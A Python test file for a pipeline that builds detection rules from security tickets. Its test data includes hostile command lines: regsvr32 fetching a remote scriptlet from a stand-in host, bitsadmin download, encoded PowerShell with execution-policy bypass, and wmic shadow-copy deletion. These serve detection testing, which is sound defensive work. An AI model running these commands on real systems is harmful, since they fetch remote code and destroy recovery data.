"""Offline Regression Tests for Task 03E Consolidated Recovery (Zero LLM Calls)."""

from __future__ import annotations

import hashlib
import json
from pathlib import Path

from backend.services.shared_retrieval_v2 import fuse_v2_research
from backend.services.task03e_recovery import (
    build_canonical_candidate_registry,
    build_task03e_candidates,
    evaluate_task03e_feasibility,
    extract_task03e_tokens,
    reconcile_task03e_claims,
    verify_task03e_c0,
)
from backend.tickets.st1_v2 import ingest_st1_v2
from scripts.run_task03_experiment import GATE5_FREEZE_SHA256, GATE5_FREEZE_ZIP, build_alias_maps

ROOT = Path(__file__).resolve().parents[2]


def test_task03e_token_extraction_flags_extensions_urls_and_2grams():
    ref = "Adversaries abuse regsvr32.exe /s /u /i:https://evil.test/a.sct scrobj.dll and netsh advfirewall firewall rules or .hta payloads."
    obs_cmd = "regsvr32.exe /s /n /u /i:https://198.51.100.55/init.sct scrobj.dll"
    toks = extract_task03e_tokens(ref, observed_commandline=obs_cmd)
    assert "/s" in toks
    assert "/u" in toks
    assert "/i" in toks
    assert ".sct" in toks
    assert ".hta" in toks
    assert "scrobj.dll" in toks
    assert "https://" in toks

    obs_netsh = "netsh advfirewall firewall add rule name=test"
    toks2 = extract_task03e_tokens(ref, observed_commandline=obs_netsh)
    assert "advfirewall firewall" in toks2


def test_canonical_registry_deduplicates_and_preserves_graph_attribution():
    obs = [{"evidence_id": "obs-1", "normalized_fields": {"Image": r"C:\Windows\System32\bitsadmin.exe", "CommandLine": "bitsadmin.exe /transfer job1"}}]
    refs = [
        {"evidence_id": "rel-flat-1", "record_kind": "attack_procedure", "retrieval_origin": "FLAT", "canonical_text": "bitsadmin.exe /transfer downloads payloads."},
        {"evidence_id": "analytic:AN0274", "record_kind": "analytic", "retrieval_origin": "GRAPH_DISCOVERED", "canonical_text": "Detects bitsadmin.exe /transfer execution."},
    ]
    gb = build_task03e_candidates(logsource_category="process_creation", detection_objective="Detect bitsadmin.exe /transfer", observed_records=obs, reference_records=refs)
    reg = build_canonical_candidate_registry(gsel_bundle=gb, reference_records=refs)
    assert reg["evidence_support_record_count"] == 4
    assert reg["unique_predicate_count"] == 2
    assert reg["canonical_candidate_count"] == 2
    assert all(c["has_graph_support"] and "analytic:AN0274" in c["graph_reference_ids"] for c in reg["canonical_candidates"])


def test_task03e_c0_normalized_stem_and_unrelated_exe_rejection():
    cdir = ROOT / "datasets/sigmagen_sied_v1/cases/pub_07_splunk_encoded_powershell"
    ticket = json.loads((cdir / "security_ticket.json").read_text(encoding="utf-8"))
    gen_evs = [json.loads(l) for l in (cdir / "generation_events.jsonl").read_text(encoding="utf-8").splitlines() if l.strip()]
    ev_src = json.loads((cdir / "evidence_sources.json").read_text(encoding="utf-8"))
    raw_text = "\n".join(o["sigmagen_observation_record"]["canonical_text"] for o in ev_src["generation_observations"])
    s1 = ingest_st1_v2(ticket_id="pub_07_splunk_encoded_powershell", title=ticket["title"], description=ticket["description"], raw_text=raw_text, structured_events=gen_evs)
    refs = [{"evidence_id": "rel-1", "record_kind": "attack_procedure", "retrieval_origin": "FLAT", "rank": 1, "score": 0.9, "provenance": {}, "canonical_text": "Adversaries execute powershell -exec bypass -enc payloads."}]
    fus = fuse_v2_research(st1_out=s1, flat_results=refs, max_reference_guidance=1)
    gb = build_task03e_candidates(logsource_category=ticket["logsource_category"], detection_objective=ticket["description"], observed_records=fus["observed_facts"], reference_records=fus["reference_guidance"])
    reg = build_canonical_candidate_registry(gsel_bundle=gb, reference_records=fus["reference_guidance"])
    feas = evaluate_task03e_feasibility(ticket=ticket, gsel_bundle=gb, canonical_registry=reg)
    assert feas["complete_c0_feasible"] is True
    assert feas["feasibility_class"] == "FEASIBLE_FOR_SELECTION"

    # Unrelated objective must still be rejected by C0!
    bad_spec = {
        "log_source": {"category": "process_creation", "product": "windows"},
        "detection_objective": "Detect cmd.exe lateral movement",
        "selection_conditions": [
            {"selection_id": h.candidate_id, "field": h.field, "operator": h.operator, "value": h.value, "evidence_ids": [h.observed_source_ref, h.reference_knowledge_id]}
            for h in gb.behavioral_hypotheses if h.field == "Image" or h.value.lower() == "-enc"
        ],
        "condition": " and ".join(h.candidate_id for h in gb.behavioral_hypotheses if h.field == "Image" or h.value.lower() == "-enc"),
    }
    bad_c0 = verify_task03e_c0(ticket=ticket, spec_dict=bad_spec, gsel_bundle=gb)
    assert not bad_c0["c0_accepted"]


def test_task03e_typed_claim_reconciliation_and_syn08_and_frozen_integrity():
    obs = [{"evidence_id": "obs-1", "normalized_fields": {"Image": r"C:\Windows\System32\wbem\wmic.exe", "CommandLine": "wmic.exe shadowcopy delete"}}]
    refs = [{"evidence_id": "rel-wmic", "record_kind": "attack_procedure", "retrieval_origin": "FLAT", "canonical_text": "Adversaries run wmic.exe shadowcopy delete to inhibit recovery."}]
    gb = build_task03e_candidates(logsource_category="process_creation", detection_objective="Detect wmic.exe shadowcopy delete", observed_records=obs, reference_records=refs)
    amaps = build_alias_maps(gb, {"reference_guidance": refs})
    sels = [{"selection_id": h.candidate_id, "field": h.field, "operator": h.operator, "value": h.value} for h in gb.behavioral_hypotheses]
    cond = " and ".join(s["selection_id"] for s in sels)

    ok_rec = reconcile_task03e_claims(
        detection_objective="Detect wmic.exe shadowcopy delete",
        required_detection_claims=["Image endswith \\wmic.exe", "CommandLine contains 'Shadowcopy Delete'"],
        contextual_notes=[],
        alias_maps=amaps,
        gsel_bundle=gb,
        selection_conditions=sels,
        condition=cond,
        logsource_category="process_creation",
    )
    assert ok_rec["status"] == "CONSISTENT"

    # SYN08 empty registry
    syn08 = build_task03e_candidates(logsource_category="unknown", detection_objective="Insufficient evidence", observed_records=[], reference_records=[])
    syn08_reg = build_canonical_candidate_registry(gsel_bundle=syn08, reference_records=[])
    syn08_feas = evaluate_task03e_feasibility(ticket={"case_id": "syn_08_insufficient_evidence_ctrl", "logsource_category": "unknown", "description": "Insufficient"}, gsel_bundle=syn08, canonical_registry=syn08_reg)
    assert syn08_feas["feasibility_class"] == "EMPTY_REGISTRY"
    assert hashlib.sha256(GATE5_FREEZE_ZIP.read_bytes()).hexdigest() == GATE5_FREEZE_SHA256
